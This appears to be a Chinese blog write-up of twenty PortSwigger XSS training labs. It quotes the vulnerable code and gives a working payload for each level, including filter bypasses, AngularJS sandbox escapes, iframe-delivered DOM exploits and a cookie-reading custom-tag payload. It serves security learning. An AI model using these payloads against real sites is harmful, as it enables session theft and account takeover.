---
title: PortSwigger XSS 靶场
categories:
  - 2026极客
  - Web
tags:
  - XSS
  - 靶场
description: web 靶场
abbrlink: 4f09ab4f
date: 2026-12-27 20:24:00
---

<!-- more -->

## 1. 第一关

- 反射型，无过滤

## 2. 第二关

- 存储型，无过滤

## 3. 第三关

- DOM 型无过滤；搜索和评论都被实体编码后展示，服务器模板回显这里打不通
- 但在做查询动作时，这段代码直接取 URL 参数进行拼接，存在 XSS（提前闭合 `document.write` 中的 img 标签，让 script 标签逃逸出来即可）
- 真正的查询是后端在做，这个函数只做记录跟踪的功能
- F12 的“元素”面板对前端分析降噪效果很好

```html
<script>
    function trackSearch(query) {
        document.write('<img src="/resources/images/tracker.gif?searchTerms='+query+'">');
    }
    var query = (new URLSearchParams(window.location.search)).get('search');
    if(query) {
        trackSearch(query);
    }
</script>
```

## 4. 第四关

- 方法变成 `innerHTML`，不能直接写 `<script>`，选择事件属性（也没有什么标签可以逃逸）
- 输入 `<img src=null onerror=alert(1)>` 即可

## 5. 第五关

- 超链接：feedback 页面有个方法无过滤提取 `returnPath` 参数作为超链接，初始值设为 `/` 即根目录，本意是点击 back 能跳转回主页，但没有限制输入
- `.attr()` 不解析 HTML，会把输入当作原始文本处理，闭合逃逸失效
- 采用 `javascript:` 伪协议，在超链接中执行 `javascript:alert(1)`

## 6. 第六关

- jQuery 选择器注入
- 查看前端源码：监听浏览器窗口的 `hashchange` 事件（`#` 后内容变化），把 `#` 后内容进行 URL 解码后放入 jQuery 选择器，再寻找 class 为 `blog-list` 的 section，在 h2 标题中筛选文字包含该变量的项，然后滚动到页面相关处
- 低版本 jQuery 如果传入字符串包含 HTML 标签，会将其作为 HTML 解析并创建 DOM 元素，而非纯选择器文本
- 尝试直接在 `#` 后输入 script 弹窗，不触发，猜测与 `innerHTML` 相似的解析规则有关
- 改为 img 事件属性，触发成功，但没有通关；通关条件是通过漏洞点让模拟受害者的浏览器弹窗，也就是需要自动变更 `#` 后的内容
- 逻辑绑定在 `hashchange` 上，直接在 `#` 后拼接 payload，hash 不会变化，无法触发
- 因此先用 `<iframe>` 预加载网站，加载完成后 `onload` 执行，payload：

```html
<iframe src="https://0aab005704cc84b7830a19ce0006007b.web-security-academy.net/#" onload="this.src += '<img src=x onerror=alert(1)>'"></iframe>
```

- 把 payload 放进攻击服务器，deliver exploit to victim 即可

```html
<script>
    $(window).on('hashchange', function(){
        var post = $('section.blog-list h2:contains(' + decodeURIComponent(window.location.hash.slice(1)) + ')');
        if (post) post.get(0).scrollIntoView();
    });
</script>
```

## 7. 第七关

- 查看源码：`<input type=text placeholder='Search the blog...' name=search value="&lt;script&gt;alert(1)&lt;/script&gt;">`
- 尖括号被编码，无法通过创建标签执行代码，只能提前闭合逃逸，借用已有标签增加新事件属性
- payload：`" onmouseover="alert(1)`；尝试 `onclick` 能触发但不显示 solve

## 8. 第八关

- 双引号被编码，无法闭合逃逸
- 尝试后发现评论中的网址会被插入超链接标签中，且可控，使用 `javascript:` 伪协议

## 9. 第九关

- 前端对输入网址做了限制：`<input pattern="(http:|https:).+" type="text" name="website">`
- 但防护放在前端都是无效的，Burp 抓包改包即可，同样用 `javascript:` 伪协议；另一种办法是 F12 把本地 DOM 里的限制删掉
- 两种办法全部失败，返回 `invalid website`，说明后端可能也做了过滤，注入点不在这里
- 重新看前端源码：先用单引号包裹输入，再 `document.write` 把输入编码后拼接进追踪统计；目标是在变量获取时就触发弹窗，但后端编码尖括号，无法创建新标签
- 输入 `'-alert(1)-'`：两端引号闭合左右引号，中间的减号让解析器进入计算状态，先尝试计算 `alert(1)` 并由此执行
- 减号的作用是连接两个字符串、防止语法错误，让表达式成为 `空串 - alert(1) - 空串`，而不是两个字符串直接相邻导致报错
- `';alert(1)//` 也能通过：闭合整句话，插入新命令，借用上下文中的 script 标签

## 10. 第十关

- 由查询库存页面源码获得：从 URL 参数 `storeId` 取值后用 `document.write` 拼接进下拉选项，无过滤，存在注入点
- 先闭合 select 标签，再写一个事件属性，payload：`&storeId=</select><img src=null onerror=alert(1) >`

```html
var stores = ["London","Paris","Milan"];
var store = (new URLSearchParams(window.location.search)).get('storeId');
document.write('<select name="storeId">');
if(store) {
    document.write('<option selected>'+store+'</option>');
}
for(var i=0;i<stores.length;i++) {
    if(stores[i] === store) {
        continue;
    }
    document.write('<option>'+stores[i]+'</option>');
}
document.write('</select>');
```

## 11. 第十一关

- AngularJS 是前端 JS 框架，`ng-app` 是它的启动标记；HTML 节点中带有 `ng-app` 时，它便会接管此区块，将其中内容做模板处理，`{{表达式}}` 就是插值语法，会自动计算其中的表达式并执行
- AngularJS 有自己的表达式沙箱/作用域，`alert` 这种全局函数不在作用域里，直接写会报错找不到，需要通过 JS 对象链获取 `Function` 去执行 `alert`
- 常见 payload：
  - `{{constructor.constructor('alert(1)')()}}`
  - `{{$on.constructor('alert(1)')()}}`
- 原理：
  - `constructor` 是对象的构造函数
  - `constructor.constructor` 能拿到 `Function`
  - `Function('alert(1)')()` 动态创建并执行函数，就调用了全局 `alert(1)`
- 前端源码中主体标签含有 `ng-app`，直接在输入框注入即可

## 12. 第十二关

- 反射型 DOM：输入被处理为 `search-results` 回显
- 在源码中获取 `searchResults.js`，找到 source 和 sink 点：`xhr.onreadystatechange = function()` 等待异步请求状态变化时回调，请求完成且状态码为 200 时，拿返回结果用 `eval` 执行
- 目标明确为获取后端返回的响应体结构，根据结构构造闭合逃逸，注入执行语句
- 在 F12 网络中找到 `search-results?search=xx` 的响应内容为 `{"results":[],"searchTerm":"xx"}`，得知输入内容被嵌入的位置
- 通过改变输入字符测绘转义黑名单，发现转义符 `\` 本身没有被转义，可以通过输入转义符进行逃逸

```js
function search(path) {
    var xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            eval('var searchResultsObj = ' + this.responseText);
            displaySearchResults(searchResultsObj);
        }
    };
    xhr.open("GET", path + window.location.search);
    xhr.send();
```

## 13. 第十三关

- 存储型 DOM：评论页面源码中，前端向后端请求数据后调用 `JSON.parse(this.responseText)`，把 JSON 转成 JS 数组
- `JSON.parse` 不同于 `eval`，只按 JSON 语法解析数据，不将内容当作代码执行
- 漏洞点在 `escape` 函数：对尖括号使用 `replace` 方法进行转义替换，但只对第一次生效
- 同时测试发现后端似乎对 `/` 也进行了实体编码，因此使用 img 事件属性，并在语句前加一对尖括号使替换函数失效
- payload：`<><img src=null onerror=alert(1)>`

```js
function loadComments(postCommentPath) {
    let xhr = new XMLHttpRequest();
    xhr.onreadystatechange = function() {
        if (this.readyState == 4 && this.status == 200) {
            let comments = JSON.parse(this.responseText);
            displayComments(comments);
        }
    };
    xhr.open("GET", postCommentPath + window.location.search);
    xhr.send();
    function escapeHTML(html) {
        return html.replace('<', '&lt;').replace('>', '&gt;');
    }
```

## 14. 第十四关

- 提示禁止几乎所有标签、属性、方法，用 Burp 爆破，返回 200 的为 body 标签
- 将 payload 改为 `<body $$=x>` 再次爆破可用属性，返回 200 的数量较多

![爆破可用属性](01-level14-bruteforce.png)

- 选择满足题意（加载时能够自动触发）的事件属性 `onresize`（页面大小发生变化时触发）
- 用 iframe 内嵌窗口预加载，`onload` 事件自动改变页面大小，然后 `onresize` 执行命令
- payload：

```html
<iframe src="https://0acb0051042f55ca89eacda6007a0068.web-security-academy.net/?search=%3Cbody%20onresize=print()%3E" onload=this.style.width='100px'></iframe>
```

- 解码后即先预加载一个“页面大小发生变化后触发命令”的网址，再添加事件属性“预加载完成后改变页面大小”

## 15. 第十五关

- 提示禁止除自定义标签外的所有标签
- 如果不是标准标签，HTML5 解析时会创建类型为 `HTMLUnknownElement` 的元素，正常放进 DOM 树，此标签具有正常标签的功能（全局属性、全局事件等）
- 所以可创建一个 `<xss>` 标签，然后用全局事件触发命令执行，选择 `onfocus`，有两种触发方法：
  - 先使用 `tabindex="1"` 让未知标签进入 Tab 顺序，变为可聚焦元素；再用 `autofocus` 属性让页面加载时自动聚焦：`<xss tabindex="1" autofocus onfocus="alert(document.cookie)">`
  - URL 锚点 `#x`：设置标签 `id="x"`，锚点会在浏览器加载后自动滚动并聚焦到 `id="x"` 的元素：`<xss id="x" tabindex="1" onfocus="alert(document.cookie)">`
- 写一个简单的网页，用 `<script>` 标签包裹 `location` 做重定向
- autofocus payload 实测成功：

```html
<script>location = 'https://0a23008403d426e180ab44e4006500ea.web-security-academy.net/?search=%3Cxss+tabindex%3D1+autofocus+onfocus%3Dalert%28document.cookie%29%3E';</script>
```

- `#x` 失败，排错后得知 `#` 不能编码，否则会被当作查询参数的一部分；更改后成功：

```html
<script>location = 'https://0ad500c603b5b5c1819549ee00be006b.web-security-academy.net/?search=%3Cxss%20id%3D%22x%22%20tabindex%3D%221%22%20onfocus%3D%22alert(document.cookie)%22%3E#x';</script>
```

## 16. 第十六关

- Burp 爆破出所有能使用的标签：`animatetransform`、`image`、`svg`、`title`
- 采用 svg + animatetransform 继续爆破出可用事件 `onbegin`
- svg 常见的 `onload` 与 `script` 标签解析实体编码两种用法在这里都被禁了，因此选择 svg + animatetransform
- svg 与 animatetransform 存在语法依赖：SVG 标签会让浏览器进入 SVG 解析环境，只有在此环境中 `animatetransform` 才会被浏览器当成 SVG 动画元素，当动画开始播放时自动触发 `onbegin` 事件
- payload：`<svg><animatetransform onbegin=alert(1)>`

## 17. 第十七关

- 输入被反射到页面规范链接标签中，尖括号被转义，无法注入新标签；引号没被转义，因此提前闭合属性，通过追加新属性实行 XSS
- 增加 `accesskey='x' onclick='alert(1)'`
- `accesskey` 是给 link 元素设置快捷键 `x`，它是 HTML 全局属性，把某个按键绑定到元素上；在 Chrome 里按下对应的 accesskey 组合键会激活/点击这个元素，进而触发它的 `onclick`
- 这样弥补了 link 元素不回显在页面上无法点击的缺陷
- payload：`%27accesskey%3D%27x%27onclick%3D%27alert(1)`

## 18. 第十八关

- 单引号和转义符被转义，无法转义转义符闭合单引号逃逸
- 输入常规 XSS 后进入前端查看源码，发现 `document.write` 处的输入被编码了，那个地方不存在闭合逃逸的可能；此处模板固定，能够改变的只有参数值
- 但前面定义并获取变量值的时候没有做过滤（输入被提取出来直接放进源码），可以用 script 结束标签提前闭合，让后面的部分逃逸出来
- payload：`</script><script>alert(1)</script>`

```js
var searchTerms = '<script>alert(1)</script>';
document.write('<img src="/resources/images/tracker.gif?searchTerms='+encodeURIComponent(searchTerms)+'">');
```

## 19. 第十九关

- 尖括号、双引号被编码，单引号被转义，但是没有转义转义符 `\`
- 直接转义转义符闭合单引号逃逸，分号结束语句，在 script 标签内执行 `alert`，`//` 双斜杠注释掉后面的语句防止报错
- payload：`\';alert(1)//`

## 20. 第二十关

- 存储型：尖括号、双引号被编码，单引号、转义符被转义，没有逃逸空间
- 发普通评论后发现网址会被插入为超链接元素
